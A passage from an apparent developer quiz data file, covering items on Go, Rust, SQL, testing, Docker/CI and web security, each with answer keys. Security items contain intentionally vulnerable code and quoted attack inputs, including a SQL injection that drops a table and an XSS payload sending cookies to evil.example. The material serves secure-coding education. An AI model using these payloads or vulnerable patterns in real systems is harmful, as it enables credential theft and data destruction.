      '  return user.getAddress().getCity().toUpperCase();',
      '}'
    ],
    options:[
      { text:'Nothing is wrong; Java auto-null-checks method chains', correct:false },
      { text:'Any of `user`, `user.getAddress()`, or `getCity()` could return null depending on incomplete data — chain them safely with `Optional`, e.g. `Optional.ofNullable(user).map(User::getAddress).map(Address::getCity).map(String::toUpperCase).orElse(null)`, or add explicit null checks', correct:true },
      { text:'Replace `.toUpperCase()` with `.toString().toUpperCase()`', correct:false },
      { text:'Mark the method `synchronized`', correct:false }
    ],
    explanation:'Java doesn\'t null-check chained method calls automatically — if a user has no address on file, `getAddress()` returns null and `.getCity()` on that null throws immediately. This is one of the most common real-world Java bugs precisely because the chain *compiles* fine and looks clean; `Optional` chaining (or defensive null checks) makes each possible absence explicit instead of trusting every link in the chain to be populated.'
  },
  {
    id:'poly-php-01', track:'polyglot-survey', lang:'php', type:'spot', difficulty:'hard', concepts:['php','sql-injection'],
    title:'PHP — SQL injection by string concatenation',
    whyMatters:'SQL injection via string concatenation is still the #1 web vulnerability in OWASP Top 10. Parameterized queries aren\'t optional — they\'re the only defense that separates code from data.',
    prompt:'This login check is vulnerable to SQL injection because user input is concatenated directly into the query. Click the line responsible.',
    hints:['Look for the line where user input ($_POST values) is concatenated into a SQL string.', 'String interpolation or concatenation of request data into SQL is always the injection point.'],
    code:[
      '$username = $_POST["username"];',
      '$password = $_POST["password"];',
      '$query = "SELECT * FROM users WHERE username = \'" . $username . "\' AND password = \'" . $password . "\'";',
      '$result = mysqli_query($conn, $query);'
    ],
    answerLine:2,
    explanation:'Building SQL by string-concatenating raw request input lets an attacker submit something like `\' OR \'1\'=\'1` as the username to bypass authentication entirely, or worse. The fix is a parameterized/prepared statement (`mysqli_prepare` with bound parameters, or PDO with `:placeholders`), which sends user input as data rather than as part of the SQL text — the database engine itself keeps the two separated regardless of what the input contains.'
  },
  {
    id:'poly-go-01', track:'polyglot-survey', lang:'go', type:'mcq', difficulty:'medium', concepts:['go','error-handling'],
    title:'Go — ignored error',
    whyMatters:'Go makes errors explicit return values, but discarding them with `_` reintroduces the silent-failure problem. A missing config file leads to a zero-value struct being used as if loaded.',
    prompt:'What\'s wrong with this snippet, and why is it a real risk in Go specifically?',
    hints:['Go returns errors explicitly — but nothing prevents you from ignoring them with `_`.', 'Both `os.ReadFile` and `json.Unmarshal` can fail. Are their errors checked?'],
    code:[
      'data, _ := os.ReadFile("config.json")',
      'var config Config',
      'json.Unmarshal(data, &config)'
    ],
    options:[
      { text:'Nothing; Go automatically panics on any ignored error', correct:false },
      { text:'Both the file-read error and the unmarshal error are discarded with `_` or unchecked — if the file is missing, `data` is nil/empty, and the code proceeds to unmarshal garbage into `config` with zero indication anything went wrong', correct:true },
      { text:'`os.ReadFile` doesn\'t return an error in modern Go versions', correct:false },
      { text:'`json.Unmarshal` should be replaced with `json.Marshal`', correct:false }
    ],
    explanation:'Go makes errors explicit return values specifically so they *can\'t* be silently swallowed by exception machinery — but nothing stops a developer from discarding them with `_` or simply not checking the returned error, which reintroduces exactly the silent-failure problem Go\'s design tries to prevent. Both calls here need `if err != nil { ... }` handling; without it, a missing config file leads to a zero-value `config` struct being used as if it were successfully loaded, which can fail in confusing ways much further downstream.'
  },
  {
    id:'poly-go-02', track:'polyglot-survey', lang:'go', type:'mcq', difficulty:'hard', concepts:['go','goroutines','concurrency'],
    title:'Go — goroutine leak',
    whyMatters:'Unbuffered channel sends block forever if no receiver is ready. When a timeout fires and the function returns, the goroutine is orphaned — never garbage collected, leaking memory and goroutines.',
    prompt:'This function starts a goroutine per call but never seems to reduce active goroutine count even after callers stop needing the result. What\'s the leak?',
    hints:['The goroutine tries to send on an unbuffered channel. Who will receive if the timeout fires first?', 'An unbuffered channel blocks the sender until someone receives. If the function already returned...'],
    code:[
      'func fetchWithTimeout(url string) string {',
      '  ch := make(chan string)',
      '  go func() {',
      '    ch <- slowFetch(url) // blocks until slowFetch returns',
      '  }()',
      '  select {',
      '  case res := <-ch:',
      '    return res',
      '  case <-time.After(2 * time.Second):',
      '    return "timeout"',
      '  }',
      '}'
    ],
    options:[
      { text:'This code has no leak; the timeout branch cleans everything up automatically', correct:false },
      { text:'If `slowFetch` takes longer than 2 seconds, the function returns "timeout" and moves on, but the goroutine is still blocked trying to send on the unbuffered channel `ch` forever, since nothing will ever receive from it again — the goroutine leaks permanently', correct:true },
      { text:'The bug is that `ch` should be a buffered channel of size 100', correct:false },
      { text:'`select` statements always leak goroutines by design', correct:false }
    ],
    explanation:'Once the `select` picks the timeout branch and the function returns, nobody is left to receive on `ch`. But the spawned goroutine is still running `slowFetch` and will eventually try `ch <- result` — on an unbuffered channel with no receiver, that send blocks forever, and the goroutine (plus everything it\'s holding onto) never gets garbage collected. Common fixes: use a buffered channel of size 1 so the send never blocks even with no receiver, or thread a `context.Context` through `slowFetch` so it can be cancelled and return early when the timeout fires.'
  },
  {
    id:'poly-rust-01', track:'polyglot-survey', lang:'rust', type:'mcq', difficulty:'medium', concepts:['rust','error-handling'],
    title:'Rust — unwrap() panic risk',
    whyMatters:'unwrap() on user input is a crash waiting to happen. In server code, an unhandled panic can take down the entire process, not just the failing request.',
    prompt:'This handler works fine in every manual test but crashes the whole service in production the first time a malformed request arrives. What\'s the issue?',
    hints:['unwrap() panics on Err — and panics in request handlers can crash the whole server.', 'What happens when someone passes a non-numeric string to .parse::<u32>()?'],
    code:[
      'fn parse_age(input: &str) -> u32 {',
      '  input.parse::<u32>().unwrap()',
      '}'
    ],
    options:[
      { text:'`.unwrap()` is always safe on `Result` types in Rust', correct:false },
      { text:'`.unwrap()` panics immediately if `parse()` returns `Err` (e.g. non-numeric or negative input) — in many server setups an unhandled panic in a request handler can take down the whole process/thread rather than just failing that one request', correct:true },
      { text:'The function should use `.expect()` instead, which behaves completely differently from `.unwrap()`', correct:false },
      { text:'`u32` cannot be parsed from a string in Rust under any circumstances', correct:false }
    ],
    explanation:'`unwrap()` is a deliberate "trust me" escape hatch that turns any `Err` into an immediate panic — perfectly fine for prototypes or cases you\'ve proven can\'t fail, but a liability on any path that touches untrusted input like a request body. The idiomatic fix is to propagate the error with `?` up to a handler that converts it into a proper error response (e.g. `input.parse::<u32>().map_err(|_| AppError::BadRequest)?`), so malformed input becomes a normal 400 response instead of a crash.'
  },
  {
    id:'poly-rust-02', track:'polyglot-survey', lang:'rust', type:'mcq', difficulty:'gotcha', concepts:['rust','concurrency','mutex'],
    title:'Rust — Mutex logic race hiding in plain sight',
    whyMatters:'Rust eliminates memory data races but not logic races. Releasing a mutex between read and write reopens the check-then-act window — a bug that compiles clean and passes all non-concurrent tests.',
    prompt:'This counter uses a `Mutex<u32>` correctly for each individual read/write — no data race, and it compiles clean. But under concurrent load the final count is still consistently wrong. Why?',
    hints:['Is the lock held across the entire read-modify-write operation, or is it released between steps?', 'Memory safety ensures no data races, but logical races can still happen if the lock is dropped between reading and writing.'],
    code:[
      'let count = counter.lock().unwrap();',
      'let current = *count;',
      'drop(count);',
      '// ... other threads can run here ...',
      'let mut count = counter.lock().unwrap();',
      '*count = current + 1;'
    ],
    options:[
      { text:'`Mutex` in Rust doesn\'t actually prevent data races; it\'s purely advisory', correct:false },
      { text:'The lock is released (`drop(count)`) between reading the value and writing the incremented value back — this reopens a check-then-act race at the *logic* level even though each individual lock/unlock is memory-safe; the fix is to hold a single lock across the whole read-modify-write, e.g. `*counter.lock().unwrap() += 1;`', correct:true },
      { text:'`u32` isn\'t a valid type to store inside a `Mutex`', correct:false },
      { text:'The bug is that `.unwrap()` should be replaced with `.lock_mut()`', correct:false }
    ],
    explanation:'Rust\'s borrow checker and `Mutex` guarantee you can\'t access the guarded data without holding the lock — that eliminates data races at the memory-safety level. But it says nothing about *when* you choose to acquire and release that lock: releasing it between the read and the write leaves a window where another thread can lock, read the same stale value, and increment from it too, silently dropping updates. This is exactly the kind of "compiles clean, still logically racy" bug that makes Rust concurrency bugs a legitimate senior-level gotcha rather than a beginner mistake — memory safety and logical correctness are separate guarantees.'
  },



  /* ============ SQL & DATABASES ============ */
  {
    id:'sql-01', track:'sql', type:'mcq', difficulty:'easy', concepts:['joins'],
    title:'Join type semantics',
    whyMatters:'Choosing the wrong join type silently drops data. INNER JOIN instead of LEFT JOIN would omit customers with zero orders — a common bug that looks correct in sample data but fails in production.',
    prompt:'You want every customer in the result, including customers who have never placed an order, with order details filled in where they exist. Which join?',
    hints:['INNER JOIN only returns rows with match on BOTH sides — customers without orders would be dropped.', 'Which join keeps ALL rows from the left table, filling NULLs where no match exists?'],
    options:[
      { text:'INNER JOIN', correct:false },
      { text:'LEFT JOIN from customers to orders', correct:true },
      { text:'RIGHT JOIN from customers to orders', correct:false },
      { text:'CROSS JOIN', correct:false }
    ],
    explanation:'INNER JOIN only returns rows with a match on both sides, which would silently drop customers with zero orders — exactly what we don\'t want. LEFT JOIN keeps every row from the left table (customers) and fills in NULLs for unmatched order columns. RIGHT JOIN would achieve the same thing but with the table order flipped, which is more error-prone to read; CROSS JOIN produces a full cartesian product, unrelated to this need.'
  },
  {
    id:'sql-02', track:'sql', type:'mcq', difficulty:'medium', concepts:['indexing','performance'],
    title:'Indexing tradeoffs',
    whyMatters:'Indexes aren\'t free — every index slows writes. Blanket-indexing a write-heavy table is a common anti-pattern that degrades insert/update performance for query patterns that may never be used.',
    prompt:'A table gets heavy write traffic (thousands of inserts/sec) and is rarely queried by anything other than its primary key. A teammate proposes adding indexes on all 12 columns "to be safe." What\'s the actual tradeoff?',
    hints:['Every index must be updated on every INSERT, UPDATE, and DELETE.', 'Indexes are for speeding up specific read patterns — they come at a write-performance cost.'],
    options:[
      { text:'More indexes are always strictly better with no downside', correct:false },
      { text:'Every index has to be updated on every insert/update/delete, so indexing all 12 columns would significantly slow down the heavy write path for query patterns that mostly don\'t exist yet — indexes should match actual query patterns, not be applied blanket', correct:true },
      { text:'Indexes only affect SELECT performance and have zero cost on writes', correct:false },
      { text:'Indexes are free in terms of both storage and write performance in modern databases', correct:false }
    ],
    explanation:'Indexes trade write cost and storage for read speed on specific access patterns — each index is its own data structure that must be kept in sync with every write. Blanket-indexing every column on a write-heavy table with narrow read patterns (mostly primary key lookups) adds real overhead to the hot path for query patterns that may never actually be used, which is the opposite of the workload\'s needs.'
  },
  {
    id:'sql-03', track:'sql', type:'mcq', difficulty:'medium', concepts:['normalization','denormalization'],
    title:'Normalization tradeoff',
    whyMatters:'Normalization isn\'t free — aggregate queries over millions of rows are expensive. Selective denormalization (maintaining a derived count) is a deliberate, well-understood tradeoff, not an anti-pattern.',
    prompt:'A reporting dashboard needs to show "total orders per customer" on every page load, computed from a fully normalized orders table with millions of rows. Query performance is now a real problem. What\'s a reasonable normalization tradeoff?',
    hints:['Fully normalized tables make aggregate queries expensive — COUNT(*) over millions of rows on every page load.', 'One approach: store a pre-computed count alongside the normalized data, updated when orders change.'],
    options:[
      { text:'Fully normalize further by splitting orders into even more tables', correct:false },
      { text:'Deliberately denormalize by maintaining a cached/derived `order_count` column on the customers table, updated via trigger or application logic, accepting slight staleness risk in exchange for O(1) reads', correct:true },
      { text:'Normalization has no performance implications; the slowness must be a missing index only', correct:false },
      { text:'Switch entirely to a NoSQL database as the only valid fix', correct:false }
    ],
    explanation:'Normalization optimizes for data integrity and avoiding update anomalies, but it isn\'t free for read-heavy aggregate queries — computing an aggregate over millions of normalized rows on every page load is expensive. A common, well-understood tradeoff is selective denormalization: maintain a derived summary value alongside the normalized source of truth, updated consistently (trigger, transaction, or event-driven), accepting the small maintenance cost for a fast, predictable read. This isn\'t "no normalization" or "switch databases" — it\'s a targeted, deliberate tradeoff.'
  },
  {
    id:'sql-04', track:'sql', type:'mcq', difficulty:'hard', concepts:['transactions','isolation'],
    title:'Transaction isolation race condition',
    whyMatters:'READ COMMITTED prevents dirty reads but not the check-then-act race. SELECT ... FOR UPDATE or an atomic conditional UPDATE is needed to serialize concurrent stock deductions — a real e-commerce inventory bug.',
    prompt:'Two transactions both run `SELECT stock FROM products WHERE id=1` (reads 10), then both independently compute `10 - 1 = 9` and `UPDATE products SET stock=9`, even though two units should have been sold, leaving stock at 8. Under READ COMMITTED isolation, why does this happen, and which fix actually closes the gap?',
    hints:['READ COMMITTED guarantees each read sees committed data, but NOT that two transactions can\'t read the same value and act on it independently.', 'The fix either locks the row during the read (SELECT ... FOR UPDATE) or combines check-and-update into one atomic operation.'],
    options:[
      { text:'This is impossible under READ COMMITTED; the isolation level already prevents it', correct:false },
      { text:'READ COMMITTED only guarantees each individual read/write sees committed data, not that the whole read-then-write sequence is atomic — the fix is either `SELECT ... FOR UPDATE` to lock the row for the duration of the transaction, or an atomic `UPDATE products SET stock = stock - 1 WHERE id=1 AND stock >= 1`', correct:true },
      { text:'The fix is to lower the isolation level to READ UNCOMMITTED', correct:false },
      { text:'Adding more indexes on the products table resolves the race', correct:false }
    ],
    explanation:'READ COMMITTED prevents dirty reads (reading uncommitted data from another transaction) but does nothing to stop two transactions from independently reading the same committed value and both acting on it before either writes back — this is the same check-then-act race seen at the application level in other tracks, just expressed as a database isolation gotcha. `SELECT ... FOR UPDATE` explicitly locks the row so the second transaction\'s read blocks until the first commits; an atomic conditional UPDATE sidesteps the read-then-write pattern entirely by letting the database do the arithmetic in one step.'
  },
  {
    id:'sql-05', track:'sql', type:'spot', difficulty:'gotcha', concepts:['orm','n-plus-one'],
    title:'ORM lazy-load N+1',
    whyMatters:'Lazy-loaded ORM relations are the silent N+1 culprit. The code "looks" clean — one line — but generates N+1 queries behind the scenes. Eager loading (.prefetch_related) is the standard fix.',
    prompt:'This ORM code looks innocent but issues one query per order to fetch line items, on top of the initial orders query. Click the line that triggers the lazy-loaded N+1.',
    hints:['Look for the line that ACCESSES a related field inside a loop — that\'s the lazy-load trigger.', 'The ORM doesn\'t fetch related data until you actually read the property, which happens once per loop iteration.'],
    code:[
      'orders = Order.objects.filter(customer_id=cid)',
      'summary = []',
      'for order in orders:',
      '    total = sum(item.price for item in order.line_items.all())',
      '    summary.append((order.id, total))'
    ],
    answerLine:3,
    explanation:'`order.line_items.all()` is a lazy relation — the ORM doesn\'t fetch line items until this line is actually evaluated, and it does so freshly for each order in the loop, one query per order. The fix is eager loading up front: e.g. `Order.objects.filter(customer_id=cid).prefetch_related("line_items")`, which fetches all related line items in a single additional batched query instead of N separate ones.'
  },

  /* ============ TESTING ============ */
  {
    id:'test-01', track:'testing', type:'mcq', difficulty:'easy', concepts:['testing-pyramid','e2e'],
    title:'Unit vs integration vs e2e boundaries',
    whyMatters:'The testing pyramid guides where to invest test effort. E2E tests catch real integration bugs but are slow and brittle — knowing which layer to write each test at separates effective suites from slow ones.',
    prompt:'A test spins up the real app server, hits a live test database, and drives a headless Chrome browser through the actual login UI. What kind of test is this, and what\'s it best used for (vs a faster alternative)?',
    hints:['This test exercises the full real stack — browser, server, database — all together.', 'The testing pyramid recommends many fast unit tests, some integration tests, and few e2e tests for critical paths.'],
    options:[
      { text:'A unit test — it\'s testing one login function in isolation', correct:false },
      { text:'An end-to-end (e2e) test, typically run via a tool like Cypress — best for validating real user flows across the whole stack, but slower and more brittle than lower-level tests, so it should cover critical paths rather than every edge case', correct:true },
      { text:'This can\'t be classified; all tests that touch a browser are the same category', correct:false },
      { text:'An integration test, because it only tests two components together', correct:false }
    ],
    explanation:'e2e tests exercise the full real system — UI, server, database — the way an actual user would, which is exactly what Cypress-style browser-driven tests are for. They\'re valuable for catching issues unit and integration tests can\'t see (real network calls, real rendering, real timing), but they\'re slow and more prone to flakiness, so the standard testing-pyramid advice is to reserve e2e coverage for critical user journeys and push edge-case coverage down into faster unit/integration tests.'
  },
  {
    id:'test-02', track:'testing', type:'mcq', difficulty:'medium', concepts:['assertions'],
    title:'Bad assertion',
    whyMatters:'Weak assertions like toBeTruthy() give false confidence. A test that passes when the function returns {} or true is worse than no test — it actively misleads the team into thinking coverage exists.',
    prompt:'What\'s weak about this test\'s assertion, specifically?',
    hints:['What values would make `toBeTruthy()` pass?', 'Does a passing test here actually prove the user was created with the right name and structure?'],
    code:[
      'test("creates a user", async () => {',
      '  const result = await createUser({name: "Ana"});',
      '  expect(result).toBeTruthy();',
      '});'
    ],
    options:[
      { text:'Nothing; `toBeTruthy()` is a perfectly sufficient assertion for any function', correct:false },
      { text:'`toBeTruthy()` passes for almost any non-falsy value (an empty object, a string, a stray boolean) — it doesn\'t verify the user was actually created with the right name, id, or shape, so the test would still pass even if createUser silently returned garbage', correct:true },
      { text:'The test should use `expect(result).not.toBeFalsy()` instead, which is functionally different', correct:false },
      { text:'`async`/`await` can\'t be used inside `test()` blocks', correct:false }
    ],
    explanation:'A weak assertion like `toBeTruthy()` gives a false sense of coverage — it turns green for almost any truthy return value, including a completely broken implementation that returns `{}` or `true`. A meaningful assertion checks the actual expected shape and values, e.g. `expect(result).toEqual({id: expect.any(String), name: "Ana"})`, so the test would actually fail if user creation broke.'
  },
  {
    id:'test-03', track:'testing', type:'mcq', difficulty:'hard', concepts:['mocking'],
    title:'Mock verification gap',
    whyMatters:'"Was it called?" isn\'t enough — "was it called with the right arguments?" is what catches real bugs. This is the most common mock verification mistake in test suites.',
    prompt:'This test mocks the email service and passes, but a real production bug (emails sent to the wrong address) slipped through anyway. What\'s missing?',
    hints:['toHaveBeenCalled() only checks IF the mock was invoked, not WITH WHAT.', 'What assertion would verify the email was sent to the correct address?'],
    code:[
      'const sendEmail = jest.fn().mockResolvedValue(true);',
      'await notifyUser(user, sendEmail);',
      'expect(sendEmail).toHaveBeenCalled();'
    ],
    options:[
      { text:'Nothing is missing; `toHaveBeenCalled()` is sufficient verification for any mock', correct:false },
      { text:'`toHaveBeenCalled()` only checks that the function was invoked at all — it says nothing about *what arguments* it was called with, so a call to `sendEmail(wrongAddress, ...)` passes the test just as easily as a correct call; the fix is `toHaveBeenCalledWith(user.email, ...)`', correct:true },
      { text:'`jest.fn()` cannot be used to mock async functions', correct:false },
      { text:'The test needs to call `sendEmail.mockClear()` before the assertion', correct:false }
    ],
    explanation:'Verifying that a mock was called is necessary but not sufficient — real bugs often live in the *arguments* passed, not whether the call happened at all. `toHaveBeenCalledWith(expectedArgs)` (or inspecting `sendEmail.mock.calls[0]` directly) actually pins down what was sent, which is what would have caught a wrong-recipient-address bug that a bare `toHaveBeenCalled()` waves straight through.'
  },
  {
    id:'test-04', track:'testing', type:'spot', difficulty:'gotcha', concepts:['async-testing'],
    title:'Async test that silently false-passes',
    whyMatters:'A try/catch in an async test without expect.assertions() means the test passes even if nothing throws — zero assertions execute. The test is actively lying about passing.',
    prompt:'This test is supposed to verify that an invalid input throws, but it passes even when nothing throws at all — completely defeating its purpose. Click the line responsible.',
    hints:['If no error is thrown, the catch block never executes — so the expect inside it never runs.', 'A test with zero assertions executed still passes by default. Think about where the catch block begins.'],
    code:[
      'test("rejects invalid input", async () => {',
      '  try {',
      '    await validateInput(null);',
      '  } catch (e) {',
      '    expect(e.message).toBe("Input required");',
      '  }',
      '});'
    ],
    answerLine:1,
    explanation:'If `validateInput(null)` doesn\'t throw at all, execution never enters the `catch` block, the `expect` inside it never runs, and the test finishes with zero assertions executed — which Jest reports as a pass by default. The test silently verifies nothing whenever the bug it\'s meant to catch (failing to throw) actually occurs. Fixes: use `await expect(validateInput(null)).rejects.toThrow("Input required")`, or add `expect.assertions(1)` at the top of the test so Jest fails it if the expected number of assertions doesn\'t run.'
  },

  /* ============ DEVOPS & DEPLOYMENT BASICS ============ */
  {
    id:'devops-01', track:'devops', type:'mcq', difficulty:'easy', concepts:['docker','dockerfile'],
    title:'Docker image layers',
    whyMatters:'Docker layer caching is the #1 CI optimization for containerized apps. Misordered Dockerfiles that copy source before installing dependencies rebuild everything on every commit.',
    prompt:'This Dockerfile rebuilds and reinstalls all npm dependencies on every single code change, even a one-line edit, making CI painfully slow. What\'s the fix?',
    hints:['Docker caches each layer based on its inputs. What causes the npm install cache to invalidate?', 'If package.json hasn\'t changed, the dependency layer can be reused — but only if it\'s built BEFORE copying other source files.'],
    code:[
      'FROM node:20',
      'WORKDIR /app',
      'COPY . .',
      'RUN npm install',
      'CMD ["node", "server.js"]'
    ],
    options:[
      { text:'Nothing can be done; Docker always reinstalls dependencies on every build', correct:false },
      { text:'Copy only `package.json`/`package-lock.json` and run `npm install` *before* copying the rest of the source — Docker caches each layer, so if the lockfile hasn\'t changed, the cached dependency layer is reused instead of reinstalling from scratch', correct:true },
      { text:'Replace `RUN npm install` with `RUN npm install --force` to skip caching issues', correct:false },
      { text:'Remove `WORKDIR` to speed up the build', correct:false }
    ],
    explanation:'Docker builds images layer by layer and caches each layer based on its inputs — `COPY . .` before `npm install` means *any* source file change invalidates the cache for that COPY layer, which cascades and invalidates the following `npm install` layer too, forcing a full reinstall every time. Reordering so dependency files are copied and installed first means that expensive layer only gets invalidated when the lockfile itself actually changes, not on every source edit.'
  },
  {
    id:'devops-02', track:'devops', type:'mcq', difficulty:'medium', concepts:['docker','multi-stage'],
    title:'.dockerignore and multi-stage builds',
    whyMatters:'1GB+ Docker images slow deployments and increase attack surface. Multi-stage builds and .dockerignore are the standard fixes, stripping build tools, dev deps, and source from production images.',
    prompt:'A production image built from a Node app ends up 1.2GB, containing the full node_modules with devDependencies, test files, .git history, and build tool caches. What combination of fixes addresses this properly?',
    hints:['One fix prevents unnecessary files from entering the build context.', 'The other fix splits the build into stages: one with dev deps for building, one with only production files for running.'],
    options:[
      { text:'Just add `RUN rm -rf node_modules/.cache` at the end of the Dockerfile', correct:false },
      { text:'Add a `.dockerignore` (excluding .git, tests, local node_modules, etc.) to keep the build context clean, and use a multi-stage build that installs/builds in one stage then copies only the compiled output and production dependencies into a slim final stage', correct:true },
      { text:'Switch the base image to `node:20` from `node:20-alpine` to reduce size', correct:false },
      { text:'Nothing can meaningfully reduce image size for a Node app', correct:false }
    ],
    explanation:'.dockerignore prevents unnecessary files (like .git, local node_modules, test fixtures) from ever entering the build context in the first place. Multi-stage builds go further: a "builder" stage can install devDependencies and run the build/compile step, but the final stage only copies the compiled artifacts and production-only dependencies, discarding everything else (build tools, dev deps, source maps if unneeded) from the shipped image. Switching to Alpine is a reasonable complementary step but doesn\'t address the devDependencies/test-files/git-history bloat on its own.'
  },
  {
    id:'devops-03', track:'devops', type:'mcq', difficulty:'medium', concepts:['ci-cd'],
    title:'CI/CD pipeline logic bug',
    whyMatters:'`|| true` is the most common CI pipeline sabotage — added to "unblock" a flaky test, then forgotten. It forces a zero exit code, making the pipeline report success for failing tests.',
    prompt:'This pipeline is supposed to block deployment when tests fail, but a broken build gets deployed to production anyway. What\'s the logic bug?',
    hints:['What does the `|| true` suffix do to the exit code of `npm test`?', 'CI systems use exit codes to decide if a step passed or failed. A forced 0 means "always pass."'],
    code:[
      '- name: Run tests',
      '  run: npm test || true',
      '- name: Deploy',
      '  run: ./deploy.sh'
    ],
    options:[
      { text:'`npm test` should be replaced with `npm run test`', correct:false },
      { text:'`|| true` swallows the test command\'s exit code and always reports success to the CI runner, so the pipeline treats a failing test suite as "step passed" and proceeds straight to the deploy step regardless of the real result', correct:true },
      { text:'The deploy step needs to run before the test step', correct:false },
      { text:'CI pipelines can\'t block deployment under any configuration', correct:false }
    ],
    explanation:'`|| true` is a shell trick that forces a command\'s exit code to always be 0 (success), no matter what the original command actually returned — often added at some point to "unblock" a flaky pipeline, then forgotten. CI systems gate subsequent steps on exit codes, so this line makes the whole test step lie about its outcome, and the deploy step runs unconditionally. Removing `|| true` (letting a real test failure produce a non-zero exit code) restores the intended gate.'
  },
  {
    id:'devops-04', track:'devops', type:'spot', difficulty:'hard', concepts:['docker','secrets'],
    title:'Leaked secret via build-time config',
    whyMatters:'Secrets baked into Docker image layers are permanently extractable with `docker history`. Even if a later RUN step unsets the variable, the earlier layer still contains the plaintext secret.',
    prompt:'This Dockerfile bakes a database password into the image itself, where it becomes permanently readable in the image\'s layer history even if a later layer "removes" it. Click the line responsible.',
    hints:['Look for a line that embeds a secret value into an ENV at build time.', 'Docker layers are immutable — once a value is written into a layer, it\'s there forever regardless of later changes.'],
    code:[
      'FROM node:20',
      'ARG DB_PASSWORD',
      'ENV DATABASE_URL=postgres://admin:${DB_PASSWORD}@db.internal:5432/app',
      'COPY . .',
      'RUN npm run build',
      'CMD ["node", "server.js"]'
    ],
    answerLine:2,
    explanation:'Baking a secret into an `ENV` (or any layer) at build time embeds it permanently in that image layer — anyone with access to the image (registry, `docker history`, an old cached layer) can extract it, even if a subsequent step tries to unset or overwrite the variable, because earlier layers remain intact in the image\'s history. Secrets like database credentials belong in runtime configuration (injected via the orchestrator\'s secret store, environment variables set at container *run* time, or a mounted secret file), never burned into the image at build time.'
  },
  {
    id:'devops-05', track:'devops', type:'mcq', difficulty:'gotcha', concepts:['environment-variables','build-time'],
    title:'Build-time vs runtime config mismatch',
    whyMatters:'Client-side bundlers inline process.env at build time, not runtime. Shipping one build to multiple environments with different runtime env vars is a silent deployment failure — the build has the value from build time burned in.',
    prompt:'A React app reads `process.env.API_URL` and it\'s replaced with a literal string at build time by the bundler. The same built bundle is then deployed unchanged to staging and production, with different `API_URL` values set in each environment\'s runtime env vars. What breaks?',
    hints:['Does the browser have access to process.env at runtime?', 'The bundler replaces `process.env.API_URL` with its literal value during the BUILD step — what value does it use?'],
    options:[
      { text:'Nothing; environment variables are always read fresh at runtime in any JS app', correct:false },
      { text:'Client-side bundlers (webpack, Vite, etc.) typically inline `process.env.API_URL` as a literal string *at build time* — the value baked into the bundle at build time is the one that ships everywhere, so setting a different runtime env var in staging vs. production has zero effect on an already-built bundle; the app needs either a separate build per environment or a runtime-injected config approach', correct:true },
      { text:'The bug is that `API_URL` should be renamed to `REACT_APP_API_URL`', correct:false },
      { text:'This only affects server-side Node apps, never client-side bundles', correct:false }
    ],
    explanation:'This is one of the most common real-world deployment footguns: build-time env substitution (standard in most client-side JS bundlers) means the "environment variable" isn\'t actually read at runtime in the browser at all — it\'s a static string baked in during the build step, once. Shipping one build artifact across multiple environments and expecting per-environment runtime env vars to take effect silently fails, because there\'s no code left in the bundle that reads `process.env` dynamically. The fix is either building a separate bundle per environment, or switching to a pattern where config is fetched/injected at container startup or page load rather than compiled in.'
  },

  /* ============ SECURITY / ETHICAL HACKING ============ */
  {
    id:'sec-01', track:'security', type:'spot', difficulty:'easy', concepts:['xss'],
    title:'Reflected XSS',
    whyMatters:'Reflected XSS is the most common web vulnerability. Unsanitized user input interpolated into HTML response lets attackers execute arbitrary JavaScript in victims\' browsers.',
    prompt:'This search results page echoes the query back to the user, and is vulnerable to reflected XSS. Click the line responsible.',
    hints:['Look for the line where user input (`req.query.q`) is interpolated directly into HTML.', 'Template literals like `${q}` don\'t escape HTML — angle brackets and script tags pass through unchanged.'],
    code:[
      'app.get("/search", (req, res) => {',
      '  const q = req.query.q;',
      '  res.send(`<h1>Results for: ${q}</h1><div id="results">...</div>`);',
      '});'
    ],
    answerLine:2,
    explanation:'The raw query string is interpolated directly into the HTML response with no escaping, so a request like `/search?q=<script>document.location=\'https://evil.example/steal?c=\'+document.cookie</script>` gets reflected straight back and executed in the victim\'s browser. The fix is to HTML-escape any user-controlled value before inserting it into markup (or use a templating engine\'s auto-escaping), and set a Content-Security-Policy as defense in depth.'
  },
  {
    id:'sec-02', track:'security', type:'mcq', difficulty:'medium', concepts:['sql-injection'],
    title:'SQL injection via parameterization gap',
    whyMatters:'Parameterized placeholders can\'t do ORDER BY — but that doesn\'t make concatenation safe. An allowlist of valid column names is the only safe approach for dynamic identifiers in SQL.',
    prompt:'A developer parameterizes the WHERE clause correctly but builds the ORDER BY clause with string concatenation from a query param, believing "it\'s just sorting, not user data in the WHERE clause, so it\'s safe." Why is this still a real SQL injection risk?',
    hints:['The database doesn\'t know or care which clause the malicious input lands in — it parses the entire string as SQL.', 'Can an attacker craft a value that, when concatenated into ORDER BY, changes the SQL structure?'],
    code:[
      'const sort = req.query.sort; // e.g. "name" or malicious input',
      'db.query(`SELECT * FROM users WHERE active=$1 ORDER BY ${sort}`, [true]);'
    ],
    options:[
      { text:'It isn\'t actually a risk — parameterized placeholders can\'t be used for ORDER BY anyway, so string interpolation is the only option and it\'s fine here', correct:false },
      { text:'Any part of a SQL string built via concatenation from user input is injectable, regardless of clause — an attacker can supply `sort=1; DROP TABLE users;--` or a subquery-based payload, since the database doesn\'t know or care which clause the malicious text landed in', correct:true },
      { text:'This is only exploitable if the database is MySQL, not PostgreSQL', correct:false },
      { text:'The fix is to remove the ORDER BY clause entirely from all queries', correct:false }
    ],
    explanation:'It\'s true that most SQL drivers don\'t support parameterized placeholders for identifiers like column names in ORDER BY — but that\'s an argument for validating the input against an allowlist, not for concatenating it unchecked. The database parses and executes whatever text ends up in the query string; it has no concept of "this clause is safe to inject into." The correct fix is to validate `sort` against a fixed allowlist of known column names (e.g. `["name","created_at"].includes(sort) ? sort : "name"`) before ever putting it in the query string.'
  },
  {
    id:'sec-03', track:'security', type:'mcq', difficulty:'medium', concepts:['csrf'],
    title:'CSRF',
    whyMatters:'Cookies are automatically attached by the browser to the target domain regardless of the request origin. Without CSRF tokens, any malicious site can forge requests on behalf of authenticated users.',
    prompt:'A banking app\'s "transfer funds" endpoint relies solely on the user\'s session cookie for authentication, with no additional protection. Why is this exploitable by a malicious third-party site, and what\'s the standard fix?',
    hints:['Cookies are sent by the browser based on the TARGET domain, not the origin page.', 'The fix involves a token that the legitimate site embeds in its forms that an attacker\'s page cannot forge.'],
    options:[
      { text:'It\'s not exploitable; cookies can only be sent by the site that set them', correct:false },
